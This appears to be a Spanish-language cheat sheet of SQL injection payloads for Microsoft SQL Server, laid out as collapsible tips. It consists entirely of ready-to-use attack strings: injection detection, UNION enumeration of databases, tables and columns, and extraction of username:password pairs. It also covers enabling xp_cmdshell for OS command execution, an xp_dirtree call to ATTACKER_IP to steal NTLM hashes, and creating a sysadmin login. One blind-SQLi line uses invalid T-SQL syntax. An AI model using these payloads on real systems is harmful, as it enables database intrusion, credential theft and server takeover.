.
>[!tip]- 🔍 Detección | `Confirmar si el parámetro es vulnerable a inyección SQL`
> ```sql
> '                                                /* Comillas simples */
> '; WAITFOR DELAY '0:0:5'-- -                     /* WAITFOR (time-based) */
> ' OR 1=1-- -                                     /* OR verdadero */
> ' AND 1=CONVERT(int,@@version)-- -               /* Error con CONVERT */
> ```

> [!tip]- ℹ️ Versión y Motor | `Obtener versión, usuario, base de datos y hostname`
> ```sql
> ' UNION SELECT NULL,@@version,NULL-- -            /* Versión de MSSQL */
> ' UNION SELECT NULL,SYSTEM_USER,NULL-- -          /* Usuario del sistema */
> ' UNION SELECT NULL,DB_NAME(),NULL-- -            /* Base de datos actual */
> ' UNION SELECT NULL,@@servername,NULL-- -         /* Hostname del servidor */
> ```

> [!tip]- 📦 Enumeración de Tablas | `Listar tablas y bases de datos del servidor`
> ```sql
> ' UNION SELECT NULL,STRING_AGG(table_name,','),NULL FROM information_schema.tables WHERE table_type='BASE TABLE'-- -  /* Listar tablas */
> ' UNION SELECT NULL,STRING_AGG(name,','),NULL FROM master..sysdatabases-- -  /* Listar bases de datos */
> ```

> [!tip]- 📋 Enumeración de Columnas | `Obtener columnas de una tabla específica`
> ```sql
> ' UNION SELECT NULL,STRING_AGG(column_name,','),NULL FROM information_schema.columns WHERE table_name='TABLE_NAME'-- -  /* Columnas de TABLE_NAME */
> ```

> [!tip]- 💾 Extracción de Datos | `Extraer datos de las tablas objetivo`
> ```sql
> ' UNION SELECT NULL,STRING_AGG(username+':'+password,','),NULL FROM users-- -  /* Datos con STRING_AGG */
> ' UNION SELECT NULL,username+':'+password,NULL FROM users-- -  /* Datos con CONCAT (+) */
> ```

> [!tip]- ⚡ Ejecución de Comandos | `Ejecutar comandos en el sistema operativo`
> ```sql
> '; EXEC xp_cmdshell 'whoami';-- -                 /* xp_cmdshell directo */
> '; EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;-- -  /* Habilitar xp_cmdshell */
> '; EXEC master..xp_dirtree '\\\\ATTACKER_IP\\share';-- -  /* NTLM hash stealing */
> '; CREATE LOGIN hacker WITH PASSWORD='P@ssw0rd'; EXEC sp_addsrvrolemember 'hacker','sysadmin';-- -  /* Crear usuario sysadmin */
> ```

> [!tip]- 🦯 Blind SQLi | `Técnicas booleanas y time-based sin respuesta visible`
> ```sql
> ' AND SUBSTRING(DB_NAME(),1,1)='a'-- -           /* Boolean - comparación de caracter */
> ' AND IF(1=1) WAITFOR DELAY '0:0:5'-- -          /* Time-based condicional */
> '; IF (SUBSTRING(DB_NAME(),1,1)='a') WAITFOR DELAY '0:0:5';-- -  /* Time-based con SUBSTRING */
> ```

